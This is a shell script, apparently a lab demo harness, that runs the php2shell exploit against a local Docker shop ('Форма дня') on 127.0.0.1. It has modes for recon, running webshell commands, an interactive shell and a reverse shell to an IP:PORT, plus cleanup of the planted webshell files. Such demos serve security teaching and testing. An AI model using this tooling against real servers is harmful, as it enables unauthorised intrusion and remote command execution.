#!/bin/sh
# Демонстрация php2shell на прямой витрине «Форма дня».
#
#   FORMA_SHOP_URL=http://127.0.0.1:8081 scripts/p2s-demo.sh check
#   FORMA_SHOP_URL=http://127.0.0.1:8081 scripts/p2s-demo.sh recon
#   FORMA_SHOP_URL=http://127.0.0.1:8081 scripts/p2s-demo.sh shell id
#   FORMA_SHOP_URL=http://127.0.0.1:8081 scripts/p2s-demo.sh shell 'ls -la /var/www/html'
#   FORMA_SHOP_URL=http://127.0.0.1:8081 scripts/p2s-demo.sh interactive
#   FORMA_SHOP_URL=http://127.0.0.1:8081 scripts/p2s-demo.sh reverse 10.0.0.1:4444
#
# P2S_DIR — каталог с репозиторием php2shell. По умолчанию ищется
# ../php2shell (рядом с проектом) или vendor/php2shell (после setup-p2s.sh).
set -eu

ROOT="$(cd "$(dirname "$0")/.." && pwd)"
URL="${FORMA_SHOP_URL:-http://127.0.0.1:8081}"
URL="${URL%/}"
TARGET="$URL/health.php"

find_p2s() {
    if [ -n "${P2S_DIR:-}" ]; then
        if [ -f "$P2S_DIR/exploit.py" ]; then
            printf '%s\n' "$P2S_DIR"
            return
        fi
        if [ -f "$ROOT/$P2S_DIR/exploit.py" ]; then
            printf '%s\n' "$ROOT/$P2S_DIR"
            return
        fi
    fi
    if [ -f "$ROOT/../php2shell/exploit.py" ]; then
        printf '%s\n' "$ROOT/../php2shell"
        return
    fi
    if [ -f "$ROOT/vendor/php2shell/exploit.py" ]; then
        printf '%s\n' "$ROOT/vendor/php2shell"
        return
    fi
    printf '%s\n' ""
}

P2S="$(find_p2s)"
if [ -z "$P2S" ]; then
    echo "Не найден php2shell. Выполните scripts/setup-p2s.sh" >&2
    echo "или задайте P2S_DIR=/путь/к/php2shell." >&2
    exit 1
fi

case "${1:-}" in
    check)
        printf 'health:  '
        curl -fsS "$TARGET"
        printf 'catalog: HTTP '
        curl -s -o /dev/null -w '%{http_code}\n' "$URL/catalog"
        ;;
    recon)
        exec python3 "$P2S/recon.py" "$TARGET"
        ;;
    shell)
        exec python3 "$P2S/exploit.py" -t "$TARGET" --cmd "${2:-id}" --mode webshell
        ;;
    interactive)
        exec python3 "$P2S/exploit.py" -t "$TARGET" -i
        ;;
    reverse)
        if [ $# -lt 2 ]; then
            echo "Использование: $0 reverse IP:PORT" >&2
            exit 2
        fi
        exec python3 "$P2S/exploit.py" -t "$TARGET" --reverse "$2"
        ;;
    cleanup)
        # Выполнять на хосте Docker, если эксплойт прервался до автоочистки.
        cd "$ROOT"
        docker compose exec -T direct rm -f \
            /var/www/html/.p2s.php /var/www/html/assets/.p2s.php \
            /tmp/.p2s.php /var/www/html/.htaccess
        echo "Веб-шелл и .htaccess удалены."
        ;;
    *)
        echo "Использование: $0 {check|recon|shell [команда]|interactive|reverse IP:PORT|cleanup}" >&2
        exit 2
        ;;
esac
